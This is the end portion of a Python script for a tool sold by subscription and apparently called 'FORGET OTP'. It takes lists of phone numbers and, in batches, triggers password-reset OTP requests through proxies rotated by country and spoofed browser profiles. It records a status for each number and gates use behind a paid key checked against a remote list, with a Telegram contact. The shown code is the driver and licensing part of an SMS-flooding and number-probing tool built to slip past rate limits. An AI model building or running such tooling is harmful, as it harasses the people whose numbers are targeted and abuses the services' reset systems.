      str(len(load_numbers_file(NUMBER_FILE)) if os.path.exists(NUMBER_FILE) else 0) + R)
    w(GY + "  browser   : " + R + BRIGHT + cfg["browser"] + R)
    w(GY + "  strict ip : " + R + BRIGHT + str(cfg["strict_geo"]) + R)
    w()
    num = input(GY + "  test number (+8801...) [Enter=skip] : " + R).strip()
    if num:
        num = normalize_num(num, cfg)
        w(GY + "  probing with engine " + R + BRIGHT + cfg["engine"] + R)
        px = next_proxy(cfg, iso_of(cc_of(num)))
        try:
            fn = engine_web if cfg["engine"] == "web" else engine_mobile
            st, note = fn(num, cfg, px)
        finally:
            release_proxy(px)
        col = TAGS.get(st, TAGS["ERR"])[1]
        w("  -> " + col + st + R + "  " + DIM + note + R)
    pause()

def screen_results():
    banner()
    w(B + GOLD + "  RESULTS" + R); rule()
    if not os.path.exists(RESULT_FILE):
        w(GY + "  empty." + R); pause(); return
    cnt = {}
    with open(RESULT_FILE, encoding="utf-8", errors="ignore") as f:
        for l in f:
            if "|" in l:
                s = l.split("|")[1]
                cnt[s] = cnt.get(s, 0) + 1
    for k, v in sorted(cnt.items(), key=lambda x: -x[1]):
        col = TAGS.get(k, TAGS["ERR"])[1]
        w("  " + col + k + R + GY + " : " + R + BRIGHT + str(v) + R)
    w(); w(GY + "  file: " + R + DIM + RESULT_FILE + R)
    pause()

def screen_paste(cfg):
    banner()
    w(B + GOLD + "  FORGET OTP - PASTE NUMBERS" + R); rule()
    w(GY + "  one per line, empty line = done" + R); w()
    nums = []
    while True:
        try:
            raw = input(BRIGHT + "  #%d : " % (len(nums) + 1) + R).strip()
        except EOFError:
            break
        if not raw:
            if nums:
                break
            continue
        d = re.sub(r"\D", "", raw)
        if d:
            nums.append("+" + d)
    if nums and preflight(cfg, "FORGET OTP - PASTE"):
        run_batch(nums, cfg)

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-n", "--numbers")
    ap.add_argument("-e", "--engine", choices=["mobile", "web"])
    ap.add_argument("-b", "--browser", choices=BROWSER_ORDER + ["random"])
    ap.add_argument("-t", "--threads", type=int)
    ap.add_argument("-l", "--lang", choices=["auto", "rotate", "fixed"])
    ap.add_argument("-x", "--proxy", choices=["direct", "file", "single"])
    ap.add_argument("-r", "--resume", action="store_true")
    a = ap.parse_args()

    cfg = load_cfg()
    if a.engine:
        cfg["engine"] = a.engine
    if a.browser:
        cfg["browser"] = a.browser
    if a.threads:
        cfg["threads"] = max(1, a.threads)
    if a.lang:
        cfg["lang_mode"] = a.lang
    if a.proxy:
        cfg["proxy_mode"] = a.proxy
    if any([a.engine, a.browser, a.threads, a.lang, a.proxy]):
        save_cfg(cfg)

    global proxy_list
    proxy_list = load_proxies()

    if a.numbers:
        nums = load_numbers_file(a.numbers)
        if a.resume:
            done = load_done()
            nums = [n for n in nums if n not in done]
        run_batch(nums, cfg)
        return

    while True:
        ch = menu(cfg)
        if ch == "1":
            nums = load_numbers_file(NUMBER_FILE) if os.path.exists(NUMBER_FILE) else []
            if not nums:
                w(BURNT + "  numbers.txt empty." + R); pause(); continue
            if preflight(cfg, "FORGET OTP - FILE"):
                run_batch(nums, cfg)
        elif ch == "2":
            screen_paste(cfg)
        elif ch == "3":
            banner()
            p = input(GY + "  path : " + R).strip().strip("'\"")
            if p and os.path.exists(p):
                nums = load_numbers_file(p)
                if nums and preflight(cfg, "FORGET OTP - PATH"):
                    run_batch(nums, cfg)
            else:
                w(BURNT + "  not found." + R); pause()
        elif ch == "4":
            screen_settings(cfg)
        elif ch == "5":
            screen_lang(cfg)
        elif ch == "6":
            proxy_list = load_proxies()
            screen_ip(cfg)
            proxy_list = load_proxies()
        elif ch == "7":
            screen_diag(cfg)
        elif ch == "8":
            screen_results()
        elif ch == "0":
            clr(); w(GOLD + "\n  bye\n" + R); sys.exit(0)



#__________________[ APPROVAL SYSTEM ]__________________#
def superuser():
    """Approval gate — shows below the logo, checks key against
    remote approval list before the tool runs."""
    import unicodedata

    UMO = "SIYAM-TOOLS-"
    try:
        uid = str(os.geteuid()) + str(os.getlogin())
    except (AttributeError, OSError):
        uid = str(os.getpid()) + str(random.randint(1000, 9999))
    id_key = "5".join(uid)
    full_key = UMO + id_key
    try:
        DARK = requests.get("https://raw.githubusercontent.com/Mrvenom01/Approval/main/Approval.txt").text
    except Exception:
        DARK = ""

    # ── approval panel, drawn right under the logo ──
    packages = [
        (BRIGHT, "3 Days",  "150 BDT", "1.20$"),
        (BRIGHT, "7 Days",  "300 BDT", "2.20$"),
        (BRIGHT, "15 Days", "500 BDT", "3.90$"),
        (BRIGHT, "30 Days", "900 BDT", "7.10$"),
    ]

    INNER = WIDTH - 2

    def display_width(text):
        total = 0
        for char in text:
            if unicodedata.combining(char):
                continue
            total += 2 if unicodedata.east_asian_width(char) in ("W", "F") else 1
        return total

    def box_row(parts):
        content = ""
        used = 0

        for color, text in parts:
            content += color + text + R
            used += display_width(text)

        padding = max(0, INNER - used)

        w(B + AMBER + "  │" + R + content +
          " " * padding + B + AMBER + "│" + R)

    def box_line(left="├", right="┤"):
        w(B + AMBER + "  " + left + "─" * INNER + right + R)

    w()
    box_line("┌", "┐")
    box_row([(R, "  ")])
    box_line()

    box_row([(B + AMBER, "  APPROVAL SYSTEM")])
    box_line()

    if full_key in DARK:
        box_row([(GRN, "  ✓ APPROVED — proceeding")])
        box_line()

        box_row([(GY, "  💰 PRICE LIST")])

        for _c, _plan, _bdt, _usd in packages:
            box_row([
                (_c, "  " + _plan),
                (GOLD, "  " + _bdt),
                (BRIGHT, "  " + _usd)
            ])

        box_line("└", "┘")
        w()
        return True

    else:
        box_row([(BURNT, "  ✗ NOT APPROVED")])
        box_line()

        box_row([(BRIGHT, "  Your Key")])

        key_width = max(10, INNER - 4)

        for i in range(0, len(full_key), key_width):
            box_row([(GOLD, "  " + full_key[i:i + key_width])])

        box_row([(GY, "  Send this key to the admin")])
        box_row([(GY, "  to get approval.")])
        box_line()

        box_row([(GY, "  💰 PRICE LIST")])

        for _c, _plan, _bdt, _usd in packages:
            box_row([
                (_c, "  " + _plan),
                (GOLD, "  " + _bdt),
                (BRIGHT, "  " + _usd)
            ])

        box_line("└", "┘")
        w()

        input(B + BRIGHT + "  [ Press Enter to open Telegram ]" + R)
        os.system("xdg-open https://t.me/SIYAMAHMED772")
        return False


if __name__ == "__main__":
    try:
        banner()
        if not superuser():
            w()
            w(B + BURNT + "  ✗ not approved. exiting." + R)
            sys.exit(0)
        main()
    except KeyboardInterrupt:
        w(BURNT + "\n\n  stopped.\n" + R)
        sys.exit(0)